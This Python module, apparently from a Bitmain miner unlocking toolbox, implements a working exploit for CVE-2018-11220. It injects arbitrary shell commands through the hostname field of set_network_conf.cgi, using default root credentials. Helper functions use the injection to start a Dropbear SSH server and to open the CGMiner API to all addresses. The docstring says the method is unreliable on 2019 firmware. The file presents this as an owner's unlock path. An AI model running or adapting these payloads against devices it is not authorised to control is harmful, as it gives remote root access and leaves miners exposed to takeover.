# SPDX-FileCopyrightText: 2026 D-Central Technologies <dev@d-central.tech>
# SPDX-License-Identifier: GPL-3.0-only

"""Hostname command injection — CVE-2018-11220 unlock for Bitmain miners.

On pre-2019 Bitmain firmware, the hostname field in the web UI is passed
unsanitized to shell commands. This allows arbitrary command execution
by setting the hostname to a value containing shell metacharacters.

This is a secondary unlock path when the signature bypass CGI overwrite
is not available but the miner's web interface is accessible.

Targets: Antminer S9/T9/S17 with stock firmware prior to ~30.0.1.3
CVE: CVE-2018-11220
Severity: Critical (remote code execution as root)

IMPORTANT: Live testing (March 2026) on July 30-31 2019 S9 firmware showed
that POST to set_network_conf.cgi triggers a miner reboot on ANY request,
even non-malicious ones. The injected command may execute but the miner
reboots immediately after, so persistent changes (like starting Dropbear)
are lost. This makes the hostname injection vector UNRELIABLE on this
firmware version — the CGI appears hardened to reboot on network changes.

D-Central Technologies, 2026
"""

from __future__ import annotations

from dcent_toolbox.transport.http import http_get, http_post
from dcent_toolbox.utils.logging import log

import httpx


async def hostname_injection(
    ip: str,
    command: str,
    username: str = "root",
    password: str = "root",
    timeout: float = 10.0,
) -> tuple[bool, str]:
    """Execute a command via hostname injection on vulnerable Bitmain firmware.

    The hostname CGI endpoint passes the hostname value to a shell command
    without proper sanitization, allowing command injection via backticks
    or $() syntax.

    Args:
        ip: Target miner IP
        command: Shell command to execute
        username: Web UI username (usually "root")
        password: Web UI password
        timeout: Request timeout

    Returns:
        (success, message) tuple
    """
    # The injection payload — the _ant_conf_hostname field gets passed to
    # a shell command unsanitized. We use backticks for command substitution.
    payload_hostname = f"`{command}`"

    url = f"http://{ip}/cgi-bin/set_network_conf.cgi"

    try:
        async with httpx.AsyncClient(timeout=timeout) as client:
            resp = await client.post(
                url,
                data={
                    "_ant_conf_hostname": payload_hostname,
                    "_ant_conf_netype": "dhcp",
                    "_ant_conf_netip": "",
                    "_ant_conf_netmask": "",
                    "_ant_conf_netgateway": "",
                    "_ant_conf_netdns": "",
                },
                auth=httpx.DigestAuth(username, password),
            )

            if resp.status_code == 200:
                return True, "Command injected via hostname field"
            else:
                return False, f"HTTP {resp.status_code}"

    except httpx.ConnectError:
        return False, f"Cannot connect to {ip}:80"
    except httpx.TimeoutException:
        return False, "Request timed out; command outcome unknown"
    except Exception as e:
        return False, f"Injection failed: {e}"


async def enable_ssh_via_hostname(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> tuple[bool, str]:
    """Enable SSH via hostname command injection.

    This is an alternative to the signature bypass + SSH enabler approach.
    Uses CVE-2018-11220 to inject a command that starts Dropbear SSH.

    Targets: Pre-2019 stock Bitmain firmware with web access.
    """
    # Background the entire command with nohup + & so the CGI returns immediately
    # without waiting for dropbear keygen (which takes seconds on slow SoCs)
    ssh_cmd = (
        "nohup sh -c '"
        "sed -i s/NO_START=1/NO_START=0/ /etc/default/dropbear 2>/dev/null; "
        "mkdir -p /etc/dropbear; "
        "dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key 2>/dev/null; "
        "/usr/sbin/dropbear -p 22 2>/dev/null"
        "' >/dev/null 2>&1 &"
    )

    return await hostname_injection(ip, ssh_cmd, username, password)


async def enable_api_via_hostname(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> tuple[bool, str]:
    """Enable CGMiner API via hostname command injection.

    Modifies bmminer.conf to enable API listen on all interfaces.
    """
    api_cmd = (
        "sed -i 's/\"api-listen\".*false/\"api-listen\" : true/' /config/bmminer.conf 2>/dev/null; "
        "sed -i 's/\"api-allow\".*\"[^\"]*\"/\"api-allow\" : \"W:0\\/0\"/' /config/bmminer.conf 2>/dev/null"
    )

    return await hostname_injection(ip, api_cmd, username, password)


async def check_vulnerable(
    ip: str,
    username: str = "root",
    password: str = "root",
) -> bool:
    """Check if a miner is vulnerable to hostname injection.

    Tests by reading the current hostname via the CGI endpoint.
    The presence of set_network_conf.cgi indicates the vulnerable endpoint exists.
    """
    resp = await http_get(
        f"http://{ip}/cgi-bin/get_network_info.cgi",
        username=username, password=password,
        timeout=5.0, digest_auth=True,
    )
    return resp is not None and resp.status_code == 200
